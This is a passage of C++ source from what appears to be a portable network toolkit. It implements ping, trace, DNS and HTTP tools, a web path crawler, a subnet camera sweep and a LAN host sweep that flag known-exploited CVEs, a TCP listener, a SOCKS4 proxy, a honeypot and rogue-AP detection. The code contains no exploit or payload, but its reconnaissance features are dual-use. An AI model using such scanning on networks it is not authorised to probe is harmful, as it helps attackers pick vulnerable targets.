        hold.stop();
        if (!ok) {
            log(err.empty() ? "could not start" : err);
            status("error");
            return;
        }
        status(cancel ? "stopped" : "finished");
    };
}

Worker ping_worker(std::string arg) {
    const std::string host = trim(arg);
    if (!valid_host(host)) {
        return [](Cancel&, const Log& log, const Status&) { log("invalid host"); };
    }
    return shell_worker(sfmt(tr("pinging %s"), host.c_str()), "timeout 15 ping -n -c 4 -W 2 " + host);
}

Worker trace_worker(std::string arg) {
    const std::string host = trim(arg);
    if (!valid_host(host)) {
        return [](Cancel&, const Log& log, const Status&) { log("invalid host"); };
    }
    const std::string cmd = "if command -v traceroute >/dev/null 2>&1; then timeout 45 traceroute -n -w 1 -q 1 -m 15 " + host +
                            "; elif command -v tracepath >/dev/null 2>&1; then timeout 45 tracepath -n -m 15 " + host +
                            "; else echo 'traceroute/tracepath not installed'; fi";
    return shell_worker(sfmt(tr("tracing %s"), host.c_str()), cmd);
}

Worker dig_worker(std::string arg) {
    return [arg](Cancel&, const Log& log, const Status& status) {
        const auto toks = split_ws(arg);
        if (toks.empty() || !valid_host(toks[0])) {
            log("usage: name [A|AAAA|CNAME|TXT|MX] [resolver ip]");
            return;
        }
        platform::DnsType type = platform::DnsType::A;
        std::string tname = "A";
        std::string resolver;
        for (size_t i = 1; i < toks.size(); ++i) {
            const std::string u = [&]() {
                std::string s = toks[i];
                for (auto& c : s) c = static_cast<char>(std::toupper(static_cast<unsigned char>(c)));
                return s;
            }();
            if (u == "A") type = platform::DnsType::A;
            else if (u == "AAAA") type = platform::DnsType::AAAA;
            else if (u == "CNAME") type = platform::DnsType::CNAME;
            else if (u == "TXT") type = platform::DnsType::TXT;
            else if (u == "MX") type = platform::DnsType::MX;
            else if (valid_host(toks[i])) {
                resolver = toks[i];
                continue;
            }
            tname = u;
        }
        status(sfmt(tr("querying %s"), toks[0].c_str()));
        std::vector<platform::DnsAnswer> answers;
        std::string err;
        if (!platform::dns_query(toks[0], type, resolver, answers, err)) {
            log("dns error: " + err);
            return;
        }
        log(sfmt("%s %s: %zu answer(s)", toks[0].c_str(), tname.c_str(), answers.size()));
        for (const auto& a : answers) log(printable(a.text));
    };
}

Worker curl_worker(std::string arg) {
    return [arg](Cancel&, const Log& log, const Status& status) {
        std::string url = trim(arg);
        if (url.empty()) {
            log("usage: url");
            return;
        }
        if (url.find("://") == std::string::npos) url = "http://" + url;
        status("GET " + url);
        const auto r = platform::http_request("GET", url, {}, 8, 4096);
        if (!r.error.empty()) {
            log("error: " + r.error);
            return;
        }
        log(sfmt("HTTP %d", r.status));
        for (const auto& l : split_lines(r.headers)) {
            if (!l.empty()) log(printable(l));
        }
        log("---");
        for (const auto& l : split_lines(r.body)) log(printable(l));
    };
}

Screen make_net_toolkit(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::NetToolkit;
    if (st.name.empty()) {
        std::vector<MenuEntry> e;
        e.push_back(stage_entry(vm, id, tr("Help"), "help"));
        e.push_back(stage_entry(vm, id, tr("Port Scan"), "ask_scan"));
        e.push_back(stage_entry(vm, id, tr("Banner Grab"), "ask_banner"));
        e.push_back(stage_entry(vm, id, "Ping", "ask_ping"));
        e.push_back(stage_entry(vm, id, "Dig", "ask_dig"));
        e.push_back(stage_entry(vm, id, tr("Trace"), "ask_trace"));
        e.push_back(stage_entry(vm, id, "Curl-lite", "ask_curl"));
        return make_options(vm, assets, tr("Net Toolkit"), std::move(e));
    }
    if (st.name == "help") {
        return make_info(vm, assets, tr("Net Toolkit Help"),
                         tr("Everyday STA network tools.\n"
                         "Join WiFi first when prompted.\n"
                         "\n"
                         "Port Scan / Banner / Ping\n"
                         "Dig: A/AAAA/CNAME/TXT/MX\n"
                         "Curl-lite: GET headers + body\n"
                         "Trace: traceroute hops\n"
                         "\n"
                         "Not full nmap/dig. Lab use."));
    }
    if (st.name == "ask_scan")
        return ask_then(vm, assets, id, tr("Port Scan"), tr("host [ports: 22,80 or 1-1024]"), "", "scan");
    if (st.name == "ask_banner") return ask_then(vm, assets, id, tr("Banner Grab"), tr("host port"), "", "banner");
    if (st.name == "ask_ping") return ask_then(vm, assets, id, "Ping", tr("host or IP"), "", "ping");
    if (st.name == "ask_dig")
        return ask_then(vm, assets, id, "Dig", tr("name [A|AAAA|MX|TXT|CNAME] [resolver]"), "", "dig");
    if (st.name == "ask_trace") return ask_then(vm, assets, id, tr("Trace"), tr("host or IP"), "", "trace");
    if (st.name == "ask_curl") return ask_then(vm, assets, id, "Curl-lite", "URL", "http://", "curl");
    if (st.name == "scan") return make_port_scan(vm, assets, st.arg);
    if (st.name == "banner") return make_run(vm, assets, tr("Banner Grab"), banner_worker(st.arg));
    if (st.name == "ping") return make_run(vm, assets, "Ping", ping_worker(st.arg));
    if (st.name == "dig") return make_run(vm, assets, "Dig", dig_worker(st.arg));
    if (st.name == "trace") return make_run(vm, assets, tr("Trace"), trace_worker(st.arg));
    if (st.name == "curl") return make_run(vm, assets, "Curl-lite", curl_worker(st.arg));
    return make_info(vm, assets, tr("Net Toolkit"), "Unknown step");
}

// ---------------------------------------------------------------------------------------------
// Recon: Web Crawler + CCTV sweep (authorized enumeration)
// ---------------------------------------------------------------------------------------------

Screen make_web_crawler(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::WebCrawler;
    if (st.name.empty())
        return ask_then(vm, assets, id, tr("Web Crawler"), tr("IP/host[:port] or URL"), "http://", "run");
    if (st.name == "run") {
        const std::string base = st.arg;
        auto scr = std::make_unique<screen::WardriveScreen>(
            vm, assets, tr("Web Crawler"), N_("Path"),
            [base](Cancel& cancel, const screen::WardriveScreen::RowsFn& set_rows,
                   const screen::WardriveScreen::StatusFn& status) {
                auto paths = platform::read_path_list(tools::config_file("crawler_wordlist.txt"));
                if (paths.empty()) paths = platform::default_crawler_paths();
                status(sfmt(trn("crawling %zu path", "crawling %zu paths", paths.size()), paths.size()));
                std::vector<screen::WardriveRow> rows;
                const auto r = platform::web_crawl(
                    base, paths,
                    [&](const std::string& s) {
                        const std::string line = printable(s);
                        if (line.rfind("base ", 0) == 0) return;
                        // "<status> <path>"
                        const auto sp = line.find(' ');
                        const std::string code = sp == std::string::npos ? "?" : line.substr(0, sp);
                        const std::string path = sp == std::string::npos ? line : line.substr(sp + 1);
                        screen::WardriveRow row;
                        row.key = path;
                        row.name = path;
                        row.mark = code;
                        row.details = {{N_("Path"), path}, {N_("Status"), code}, {"URL", base + path}};
                        rows.push_back(std::move(row));
                        set_rows(rows);
                    },
                    [&]() { return cancel.load(); });
                status(sfmt(tr("tried %d  hits %d"), r.tried, r.hits));
            });
        scr->set_show_channel(false);
        scr->set_show_rssi(false);
        return scr;
    }
    return make_info(vm, assets, tr("Web Crawler"), "Unknown step");
}

Screen make_cctv(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::Cctv;
    if (st.name.empty()) {
        std::string err;
        const auto iface = platform::default_route_iface(err);
        const std::string seed = !iface.gateway.empty() ? iface.gateway : iface.ipv4;
        return ask_then(vm, assets, id, tr("CCTV Scan"), tr("seed IP (sweeps its /24)"), seed, "run");
    }
    if (st.name == "run") {
        const std::string seed = st.arg;
        auto scr = std::make_unique<screen::WardriveScreen>(
            vm, assets, tr("CCTV Scan"), "IP",
            [seed, cve = cve_data(assets), cve_cache = std::map<std::string, int>{}](
                Cancel& cancel, const screen::WardriveScreen::RowsFn& set_rows,
                const screen::WardriveScreen::StatusFn& status) mutable {
                // Known-exploited CVEs for a host's Server product (cached per product token).
                auto cve_for = [&](const std::string& product) -> std::string {
                    const std::string tok = tools::cve_vendor_token(product);
                    if (tok.empty()) return "-";
                    auto it = cve_cache.find(tok);
                    const int n = it != cve_cache.end() ? it->second
                                                        : (cve_cache[tok] = tools::cve_count(cve, tok));
                    return n > 0 ? std::to_string(n) : "-";
                };
                auto paths = platform::read_path_list(tools::config_file("cctv_paths.txt"));
                if (paths.empty()) paths = platform::default_cctv_paths();
                status(sfmt(tr("sweeping %s"), (seed + "/24").c_str()));
                std::vector<screen::WardriveRow> rows;
                const auto r = platform::http_sweep(
                    seed, paths,
                    [&](const std::string& s) {
                        const std::string line = printable(s);
                        // "<ip>  HTTP <status>[  camera?][  srv=<server>]"
                        const auto sp = line.find(' ');
                        const std::string ip = sp == std::string::npos ? line : line.substr(0, sp);
                        const bool camera = line.find("[camera?]") != std::string::npos;
                        std::string http_status = "?";
                        const auto http = line.find("HTTP ");
                        if (http != std::string::npos) {
                            const auto end = line.find_first_not_of("0123456789", http + 5);
                            http_status = line.substr(http + 5, (end == std::string::npos ? line.size() : end) - (http + 5));
                        }
                        const auto sv = line.find("srv=");
                        const std::string server = sv == std::string::npos ? std::string() : line.substr(sv + 4);
                        screen::WardriveRow row;
                        row.key = ip;
                        row.name = ip;
                        row.mark = camera ? "CAMERA" : "HTTP";
                        row.details = {{"IP", ip},
                                       {N_("Status"), http_status},
                                       {N_("Server"), server.empty() ? "-" : server},
                                       {"CVE", cve_for(server)},
                                       {N_("Seed"), seed}};
                        rows.push_back(std::move(row));
                        set_rows(rows);
                    },
                    [&]() { return cancel.load(); });
                status(sfmt(tr("tried %d  hosts %d"), r.tried, r.hits));
            });
        auto* raw = scr.get();
        scr->set_row_menu([&vm, raw](const screen::WardriveRow& row)
                              -> std::vector<view::widgets::ContextAction> {
            std::string server, cve;
            for (const auto& kv : row.details) {
                if (kv.first == "Server") server = kv.second;
                else if (kv.first == "CVE") cve = kv.second;
            }
            std::vector<view::widgets::ContextAction> acts;
            acts.push_back({tr("Details"), view::ICON_INFO, [raw]() { raw->show_details(); }});
            const std::string tok = tools::cve_vendor_token(server);
            if (!tok.empty() && cve != "-" && !cve.empty()) {
                // i18n: max 168 px at 14
            acts.push_back({sfmt(tr("CVE findings (%s)"), cve.c_str()), view::ICON_MAGNIFYING_GLASS,
                                [&vm, tok]() { nav(vm, ToolId::PocketCvss, "results", tok); }});
            }
            return acts;
        });
        scr->set_show_channel(false);
        scr->set_show_rssi(false);
        return scr;
    }
    return make_info(vm, assets, tr("CCTV Scan"), "Unknown step");
}

// ---------------------------------------------------------------------------------------------
// Net tools: ScanHosts
// ---------------------------------------------------------------------------------------------

std::string neigh_mac(const std::string& line) {
    const auto toks = split_ws(line);
    for (size_t i = 0; i + 1 < toks.size(); ++i) {
        if (toks[i] == "lladdr") return toks[i + 1];
    }
    return {};
}

Screen make_scan_hosts(VM& vm, AssetManager& assets, const std::string& param) {
    auto scr = std::make_unique<screen::WardriveScreen>(
        vm, assets, tr("Scan Hosts"), "IP",
        [param, cve = cve_data(assets), cve_cache = std::map<std::string, int>{}](
            Cancel& cancel, const screen::WardriveScreen::RowsFn& set_rows,
            const screen::WardriveScreen::StatusFn& status) mutable {
            // Known-exploited CVEs for a host's MAC vendor (cached per vendor token).
            auto cve_for = [&](const std::string& vendor) -> std::string {
                const std::string tok = tools::cve_vendor_token(vendor);
                if (tok.empty()) return "-";
                auto it = cve_cache.find(tok);
                const int n = it != cve_cache.end() ? it->second
                                                    : (cve_cache[tok] = tools::cve_count(cve, tok));
                return n > 0 ? std::to_string(n) : "-";
            };
            std::string err;
            platform::NetIface pick;
            const std::string want = trim(param);
            if (!want.empty()) {
                pick = platform::find_iface(want, err);
            } else {
                pick = platform::default_route_iface(err);
                if (pick.name.empty()) {
                    for (const auto& i : platform::list_net_ifaces(err)) {
                        if (i.up && !i.ipv4.empty() && i.name != "lo") {
                            pick = i;
                            break;
                        }
                    }
                }
            }
            if (pick.name.empty() || !valid_host(pick.name)) {
                status("no usable interface" + (err.empty() ? std::string() : ": " + err));
                return;
            }
            if (pick.ipv4.empty()) {
                status("interface has no IPv4 address");
                return;
            }

            struct Host {
                std::string ip;
                std::string mac;
                std::string raw;
                std::string mark;
            };
            std::map<std::string, Host> hosts;

            auto publish = [&]() {
                std::vector<screen::WardriveRow> rows;
                for (const auto& kv : hosts) {
                    const Host& h = kv.second;
                    screen::WardriveRow row;
                    row.key = h.ip;
                    row.name = h.ip;
                    row.mark = h.mark;
                    const std::string vendor = h.mac.empty() ? std::string() : tools::oui::lookup(h.mac).vendor;
                    row.details = {{"IP", h.ip},
                                   {"MAC", h.mac.empty() ? "-" : h.mac},
                                   {N_("Vendor"), vendor.empty() ? "-" : vendor},
                                   {"CVE", cve_for(vendor)},
                                   {N_("Iface"), pick.name},
                                   {N_("Neigh"), h.raw.empty() ? "-" : h.raw}};
                    rows.push_back(std::move(row));
                }
                std::sort(rows.begin(), rows.end(),
                          [](const screen::WardriveRow& a, const screen::WardriveRow& b) { return a.name < b.name; });
                set_rows(std::move(rows));
            };

            std::string out;
            status(N_("reading neighbour table"));
            platform::run_shell("ip neigh show dev " + pick.name + " 2>&1", out);
            for (const auto& l : split_lines(out)) {
                if (l.empty() || l.find("FAILED") != std::string::npos) continue;
                const auto toks = split_ws(l);
                if (toks.empty()) continue;
                Host& h = hosts[toks[0]];
                h.ip = toks[0];
                h.mac = neigh_mac(l);
                h.raw = printable(l);
                h.mark = "NEIGH";
            }
            publish();

            in_addr ia{};
            if (inet_pton(AF_INET, pick.ipv4.c_str(), &ia) != 1) {
                status("bad local address");
                return;
            }
            int prefix = pick.prefix > 0 ? pick.prefix : 24;
            if (prefix < 24) prefix = 24;
            if (prefix >= 31) {
                status("subnet too small to sweep");
                return;
            }
            const uint32_t ip = ntohl(ia.s_addr);
            const uint32_t mask = ~((1u << (32 - prefix)) - 1u);
            const uint32_t net = ip & mask;
            const uint32_t count = 1u << (32 - prefix);
            std::vector<std::string> targets;
            for (uint32_t h = 1; h + 1 < count && targets.size() < 254; ++h) {
                const uint32_t a = net + h;
                if (a == ip) continue;
                in_addr t{};
                t.s_addr = htonl(a);
                char buf[INET_ADDRSTRLEN];
                inet_ntop(AF_INET, &t, buf, sizeof(buf));
                targets.emplace_back(buf);
            }
            constexpr size_t kBatch = 24;
            int alive = 0;
            for (size_t i = 0; i < targets.size() && !cancel; i += kBatch) {
                std::string cmd = "for ip in";
                for (size_t j = i; j < std::min(i + kBatch, targets.size()); ++j) cmd += " " + targets[j];
                cmd += "; do (ping -n -c 1 -W 1 $ip >/dev/null 2>&1 && echo $ip) & done; wait";
                status(sfmt(tr("sweep %zu/%zu"), std::min(i + kBatch, targets.size()), targets.size()));
                platform::run_shell(cmd, out);
                for (const auto& l : split_lines(out)) {
                    const std::string tip = trim(l);
                    if (tip.empty()) continue;
                    ++alive;
                    Host& h = hosts[tip];
                    h.ip = tip;
                    if (h.mark.empty()) h.mark = "ALIVE";
                    else if (h.mark == "NEIGH") h.mark = "ALIVE";
                }
                publish();
            }
            if (cancel) return;
            platform::run_shell("ip neigh show dev " + pick.name + " 2>&1", out);
            for (const auto& l : split_lines(out)) {
                if (l.empty() || l.find("FAILED") != std::string::npos || l.find("INCOMPLETE") != std::string::npos)
                    continue;
                const auto toks = split_ws(l);
                if (toks.empty()) continue;
                Host& h = hosts[toks[0]];
                h.ip = toks[0];
                h.mac = neigh_mac(l);
                h.raw = printable(l);
                if (h.mark.empty()) h.mark = "NEIGH";
            }
            publish();
            status(sfmt(tr("done: %d alive, %zu neighbours"), alive, hosts.size()));
        });
    auto* raw = scr.get();
    scr->set_row_menu([&vm, raw](const screen::WardriveRow& row)
                          -> std::vector<view::widgets::ContextAction> {
        std::string vendor, cve;
        for (const auto& kv : row.details) {
            if (kv.first == "Vendor") vendor = kv.second;
            else if (kv.first == "CVE") cve = kv.second;
        }
        std::vector<view::widgets::ContextAction> acts;
        acts.push_back({tr("Details"), view::ICON_INFO, [raw]() { raw->show_details(); }});
        const std::string tok = tools::cve_vendor_token(vendor);
        if (!tok.empty() && cve != "-" && !cve.empty()) {
            // i18n: max 168 px at 14
            acts.push_back({sfmt(tr("CVE findings (%s)"), cve.c_str()), view::ICON_MAGNIFYING_GLASS,
                            [&vm, tok]() { nav(vm, ToolId::PocketCvss, "results", tok); }});
        }
        return acts;
    });
    scr->set_show_channel(false);
    scr->set_show_rssi(false);
    return scr;
}

// ---------------------------------------------------------------------------------------------
// Net tools: TCP listen / client / telnet / SOCKS4 / honeypot
// ---------------------------------------------------------------------------------------------

Worker listen_worker(uint16_t port) {
    return [port](Cancel& cancel, const Log& log, const Status& status) {
        std::string err;
        int lfd = listen_on("0.0.0.0", port, err);
        if (lfd < 0) {
            log("listen failed: " + err);
            status("error");
            return;
        }
        status(sfmt(tr("listening :%u"), port));
        log(sfmt("listening on 0.0.0.0:%u", port));
        while (!cancel) {
            std::string peer;
            int cfd = accept_poll(lfd, cancel, 250, &peer);
            if (cfd < 0) continue;
            log("peer " + peer);
            status(sfmt(tr("connected: %s"), peer.c_str()));
            session_loop(cfd, cancel, log, false);
            close_fd(cfd);
            log("closed " + peer);
            status(sfmt(tr("listening :%u"), port));
        }
        close_fd(lfd);
    };
}

Worker client_worker(std::string arg, uint16_t def_port, bool telnet) {
    return [arg, def_port, telnet](Cancel& cancel, const Log& log, const Status& status) {
        std::string host;
        uint16_t port = 0;
        if (!split_host_port(arg, host, port, def_port)) {
            log("usage: host:port");
            return;
        }
        status(sfmt(tr("connecting %s:%u"), host.c_str(), port));
        std::string err;
        int fd = connect_tcp(host, port, 5000, cancel, err);
        if (fd < 0) {
            log("connect failed: " + err);
            return;
        }
        log(sfmt("connected to %s:%u", host.c_str(), port));
        status("connected");
        session_loop(fd, cancel, log, telnet);
        close_fd(fd);
        log("connection closed");
    };
}

void relay(int a, int b, Cancel& cancel) {
    uint8_t buf[4096];
    while (!cancel) {
        pollfd p[2] = {{a, POLLIN, 0}, {b, POLLIN, 0}};
        const int r = ::poll(p, 2, 200);
        if (r < 0) {
            if (errno == EINTR) continue;
            return;
        }
        if (r == 0) continue;
        for (int i = 0; i < 2; ++i) {
            if (!(p[i].revents & (POLLIN | POLLHUP | POLLERR))) continue;
            const ssize_t n = ::recv(p[i].fd, buf, sizeof(buf), 0);
            if (n <= 0) return;
            if (!send_all(i == 0 ? b : a, buf, static_cast<size_t>(n))) return;
        }
    }
}

void socks4_handle(int cfd, Cancel& cancel, const Log& log) {
    uint8_t hdr[8];
    auto fail = [&](const char* why) {
        uint8_t rep[8] = {0, 91, 0, 0, 0, 0, 0, 0};
        send_all(cfd, rep, 8);
        log(std::string("socks4: ") + why);
        ::close(cfd);
    };
    if (read_exact(cfd, hdr, 8, cancel, 3000) != 1) {
        ::close(cfd);
        return;
    }
    if (hdr[0] != 4 || hdr[1] != 1) return fail("unsupported request");
    const uint16_t port = static_cast<uint16_t>((hdr[2] << 8) | hdr[3]);
    auto read_cstr = [&](std::string& s) {
        s.clear();
        for (int i = 0; i < 255; ++i) {
            uint8_t c = 0;
            if (read_exact(cfd, &c, 1, cancel, 3000) != 1) return false;
            if (c == 0) return true;
            s.push_back(static_cast<char>(c));
        }
        return false;
    };
    std::string userid;
    if (!read_cstr(userid)) return fail("bad userid");
    std::string host;
    if (hdr[4] == 0 && hdr[5] == 0 && hdr[6] == 0 && hdr[7] != 0) {
        if (!read_cstr(host) || !valid_host(host)) return fail("bad hostname");
    } else {
        host = sfmt("%u.%u.%u.%u", hdr[4], hdr[5], hdr[6], hdr[7]);
    }
    std::string err;
    int up = connect_tcp(host, port, 5000, cancel, err);
    if (up < 0) return fail(("connect failed " + host + ": " + err).c_str());
    uint8_t ok[8] = {0, 90, hdr[2], hdr[3], hdr[4], hdr[5], hdr[6], hdr[7]};
    send_all(cfd, ok, 8);
    log(sfmt("CONNECT %s:%u", host.c_str(), port));
    relay(cfd, up, cancel);
    ::close(up);
    ::close(cfd);
}

Worker socks4_worker(std::string param) {
    return [param](Cancel& cancel, const Log& log, const Status& status) {
        std::string addr = "127.0.0.1";
        uint16_t port = 1080;
        const std::string p = trim(param);
        if (p.rfind("bind:", 0) == 0) {
            // Explicit opt-in for a non-loopback listener: bind:ADDR[:PORT]
            std::string spec = p.substr(5);
            const auto colon = spec.rfind(':');
            if (colon != std::string::npos) {
                if (!parse_port(spec.substr(colon + 1), port)) {
                    log("bad port in bind:ADDR[:PORT]");
                    return;
                }
                spec = spec.substr(0, colon);
            }
            in_addr probe{};
            if (inet_pton(AF_INET, spec.c_str(), &probe) != 1) {
                log("bind address must be IPv4");
                return;
            }
            addr = spec;
            if (addr != "127.0.0.1") log("WARNING: proxy is open to the network on " + addr);
        } else if (!p.empty() && !parse_port(p, port)) {
            log("bad port: " + p);
            return;
        }
        std::string err;
        int lfd = listen_on(addr, port, err);
        if (lfd < 0) {
            log("listen failed: " + err);
            status("error");
            return;
        }
        log(sfmt("SOCKS4 on %s:%u", addr.c_str(), port));
        status(sfmt(tr("listening %s:%u"), addr.c_str(), port));

        struct Conn {
            std::thread th;
            std::shared_ptr<std::atomic<bool>> done;
        };
        std::vector<Conn> conns;
        while (!cancel) {
            for (auto it = conns.begin(); it != conns.end();) {
                if (it->done->load()) {
                    it->th.join();
                    it = conns.erase(it);
                } else {
                    ++it;
                }
            }
            const int cfd = accept_poll(lfd, cancel, 250);
            if (cfd < 0) continue;
            if (conns.size() >= 16) {
                ::close(cfd);
                continue;
            }
            Conn c;
            c.done = std::make_shared<std::atomic<bool>>(false);
            auto done = c.done;
            Log lg = log;
            c.th = std::thread([cfd, done, lg, &cancel]() {
                socks4_handle(cfd, cancel, lg);
                done->store(true);
            });
            conns.push_back(std::move(c));
        }
        for (auto& c : conns) c.th.join();
        close_fd(lfd);
    };
}

std::string find_honeypot_helper() {
    const char* candidates[] = {
        "/usr/lib/kvxputerzero/kvxputerzero-honeypot",
        "/usr/libexec/kvxputerzero/kvxputerzero-honeypot",
        "/usr/bin/kvxputerzero-honeypot",
    };
    for (const char* c : candidates) {
        if (::access(c, X_OK) == 0) return c;
    }
    char self[4096];
    const ssize_t n = ::readlink("/proc/self/exe", self, sizeof(self) - 1);
    if (n > 0) {
        self[n] = 0;
        std::string sibling = self;
        const auto slash = sibling.rfind('/');
        if (slash != std::string::npos) {
            sibling = sibling.substr(0, slash + 1) + "kvxputerzero-honeypot";
            if (::access(sibling.c_str(), X_OK) == 0) return sibling;
        }
    }
    return {};
}

Worker honeypot_worker() {
    return [](Cancel& cancel, const Log& log, const Status& status) {
        const std::string helper = find_honeypot_helper();
        if (helper.empty()) {
            log("kvxputerzero-honeypot missing (reinstall kvxputerzero package)");
            status("error");
            return;
        }

        int out_pipe[2]{-1, -1};
        int in_pipe[2]{-1, -1};
        if (::pipe(out_pipe) != 0 || ::pipe(in_pipe) != 0) {
            log("pipe failed");
            status("error");
            return;
        }
        const pid_t pid = ::fork();
        if (pid < 0) {
            log("fork failed");
            ::close(out_pipe[0]);
            ::close(out_pipe[1]);
            ::close(in_pipe[0]);
            ::close(in_pipe[1]);
            status("error");
            return;
        }
        if (pid == 0) {
            ::dup2(in_pipe[0], STDIN_FILENO);
            ::dup2(out_pipe[1], STDOUT_FILENO);
            ::close(in_pipe[0]);
            ::close(in_pipe[1]);
            ::close(out_pipe[0]);
            ::close(out_pipe[1]);
            ::execl(helper.c_str(), "kvxputerzero-honeypot", static_cast<char*>(nullptr));
            _exit(127);
        }
        ::close(in_pipe[0]);
        ::close(out_pipe[1]);
        const int stdin_fd = in_pipe[1];
        const int stdout_fd = out_pipe[0];
        ::fcntl(stdout_fd, F_SETFL, ::fcntl(stdout_fd, F_GETFL, 0) | O_NONBLOCK);

        status(N_("starting honeypot"));
        std::string buf;
        bool ok_seen = false;
        while (!cancel) {
            pollfd pfd{};
            pfd.fd = stdout_fd;
            pfd.events = POLLIN;
            const int pr = ::poll(&pfd, 1, 200);
            if (pr < 0) {
                if (errno == EINTR) continue;
                log("poll failed");
                break;
            }
            if (pr == 0) continue;
            if (pfd.revents & (POLLERR | POLLHUP | POLLNVAL)) break;

            char chunk[512];
            const ssize_t n = ::read(stdout_fd, chunk, sizeof(chunk));
            if (n == 0) break;
            if (n < 0) {
                if (errno == EAGAIN || errno == EWOULDBLOCK) continue;
                log("read failed");
                break;
            }
            buf.append(chunk, chunk + n);
            size_t pos;
            while ((pos = buf.find('\n')) != std::string::npos) {
                std::string line = buf.substr(0, pos);
                buf.erase(0, pos + 1);
                while (!line.empty() && (line.back() == '\r' || line.back() == ' ')) line.pop_back();
                if (line.empty()) continue;
                if (!ok_seen) {
                    if (line.rfind("ERR ", 0) == 0) {
                        log(line.substr(4));
                        status("error");
                        cancel = true;
                        break;
                    }
                    if (line == "OK") {
                        ok_seen = true;
                        continue;
                    }
                    // Pre-OK bind failures (one line per port).
                    log(line);
                    continue;
                }
                if (line.rfind("listening ", 0) == 0) {
                    status(sfmt(tr("listening %s"), line.c_str() + 10));
                    log(line);
                } else if (line.rfind("hits ", 0) == 0) {
                    status(sfmt(tr("hits %s"), line.c_str() + 5));
                } else {
                    log(line);
                }
            }
        }

        const char q = 'Q';
        (void)::write(stdin_fd, &q, 1);
        ::close(stdin_fd);
        ::close(stdout_fd);
        ::kill(pid, SIGTERM);
        int wstatus = 0;
        ::waitpid(pid, &wstatus, 0);
        if (!ok_seen) status("error");
        else status("stopped");
    };
}

Screen make_honeypot(VM& vm, AssetManager& assets, const Stage& st) {
    const ToolId id = ToolId::HoneyPot;
    if (st.name == "help") {
        return make_info(
            vm, assets, tr("HoneyPot Help"),
            tr("Listens on TCP ports 22 (SSH), 23 (Telnet), and 80 (HTTP).\n"
            "When something connects, it reads a short banner, replies "
            "\"honeypot\", closes the socket, and logs the peer.\n\n"
            "How to use:\n"
            "1. Open HoneyPot > Start.\n"
            "2. Enter your administrator password once if asked "
            "(grants CAP_NET_BIND_SERVICE on the helper).\n"
            "3. Watch the log for hits. Esc stops.\n\n"
            "Notes:\n"
            "- Port 22 is often already used by sshd. That is normal — "
            "the app keeps listening on the ports that bind successfully "
            "(typically 23 and 80).\n"
            "- This is a detect-only decoy. It does not forward traffic "
            "or store payloads.\n"
            "- Needs the kvxputerzero-honeypot helper from the package."));
    }
    if (st.name == "run") {
        if (!platform::honeypot_helper_ready()) return ask_net_caps(vm, assets, id, "run");
        return make_run(vm, assets, tr("HoneyPot"), honeypot_worker());
    }
    std::vector<MenuEntry> e;
    e.push_back(stage_entry(vm, id, tr("Start"), "run"));
    e.push_back(stage_entry(vm, id, tr("Help"), "help"));
    return make_options(vm, assets, tr("HoneyPot"), std::move(e));
}

Screen make_tcp_tool(VM& vm, AssetManager& assets, ToolId id, const Stage& st) {
    const char* title = id == ToolId::ListenTcp ? tr("Listen TCP") : (id == ToolId::Telnet ? tr("TelNET") : tr("Client TCP"));
    if (st.name != "run") {
        const char* hint = id == ToolId::ListenTcp ? tr("port to listen on") : tr("host:port");
        const std::string initial = id == ToolId::Telnet ? "" : (id == ToolId::ListenTcp ? "4444" : "");
        return ask_then(vm, assets, id, title, hint, initial, "run");
    }
    if (id == ToolId::ListenTcp) {
        uint16_t port = 0;
        if (!parse_port(st.arg, port)) return make_info(vm, assets, title, "Invalid port");
        return make_run(vm, assets, title, listen_worker(port));
    }
    return make_run(vm, assets, title, client_worker(st.arg, id == ToolId::Telnet ? 23 : 80, id == ToolId::Telnet));
}

// ---------------------------------------------------------------------------------------------
// Net tools: LanWatch / PineAP hunter / Open networks / AP detail
// ---------------------------------------------------------------------------------------------

Worker lan_watch_worker() {
    return [](Cancel& cancel, const Log& log, const Status& status) {
        std::string err;
        const auto route = platform::default_route_iface(err);
        if (route.gateway.empty() || !valid_host(route.gateway)) {
            log("no default gateway" + (err.empty() ? std::string() : ": " + err));
            return;
        }
        const std::string gw = route.gateway;
        log(sfmt("watching gateway %s via %s", gw.c_str(), route.name.c_str()));
        std::string last;
        int polls = 0;
        while (!cancel) {
            std::string out;
            platform::run_shell("ping -n -c 1 -W 1 " + gw + " >/dev/null 2>&1; ip neigh show " + gw + " 2>&1", out);
            std::string mac;
            for (const auto& l : split_lines(out)) {
                mac = neigh_mac(l);
                if (!mac.empty()) break;
            }
            ++polls;
            if (mac.empty()) {
                status(sfmt(tr("gw %s: no MAC (%d)"), gw.c_str(), polls));
            } else {
                if (last.empty()) {
                    log("gateway MAC " + mac);
                } else if (mac != last) {
                    log("ALERT gateway MAC changed " + last + " -> " + mac);
                    std::string berr;
                    platform::beep(berr);
                }
                last = mac;
                status(sfmt(tr("gw %s %s (%d)"), gw.c_str(), mac.c_str(), polls));
            }
            sleep_cancel(cancel, 3000);
        }
    };
}

screen::WardriveScreen::WorkerFn pineap_table_worker() {
    return [](Cancel& cancel, const screen::WardriveScreen::RowsFn& set_rows,
              const screen::WardriveScreen::StatusFn& status) {
        std::map<std::string, std::set<std::string>> ssids_by_bssid;
        std::map<std::string, std::set<std::string>> bssids_by_ssid;
        std::map<std::string, platform::WifiAp> latest;  // bssid → last sighting
        int scans = 0;
        bool ever_ok = false;
        status("scanning...");
        while (!cancel) {
            std::string err;
            const auto aps = platform::wifi_scan(err, cancel_ptr(cancel));
            if (aps.empty() && !err.empty()) {
                if (cancel) break;
                status("scan error: " + err);
                if (!ever_ok) return;
                sleep_cancel(cancel, 3000);
                continue;
            }
            ever_ok = true;
            ++scans;
            for (const auto& ap : aps) {
                if (ap.ssid.empty() || ap.bssid.empty()) continue;
                ssids_by_bssid[ap.bssid].insert(ap.ssid);
                bssids_by_ssid[ap.ssid].insert(ap.bssid);
                latest[ap.bssid] = ap;
            }
            std::vector<screen::WardriveRow> rows;
            for (const auto& kv : ssids_by_bssid) {
                if (kv.second.size() < 2) continue;
                screen::WardriveRow row;
                row.key = "b:" + kv.first;
                row.name = kv.first;
                row.radio = "wifi";
                row.mark = "PINEAP";
                const auto it = latest.find(kv.first);
                if (it != latest.end()) {
                    row.channel = it->second.channel < 0 ? "-" : std::to_string(it->second.channel);
                    row.rssi = std::to_string(it->second.rssi);
                }
                row.details.push_back({"BSSID", kv.first});
                row.details.push_back({"SSIDs", std::to_string(kv.second.size())});
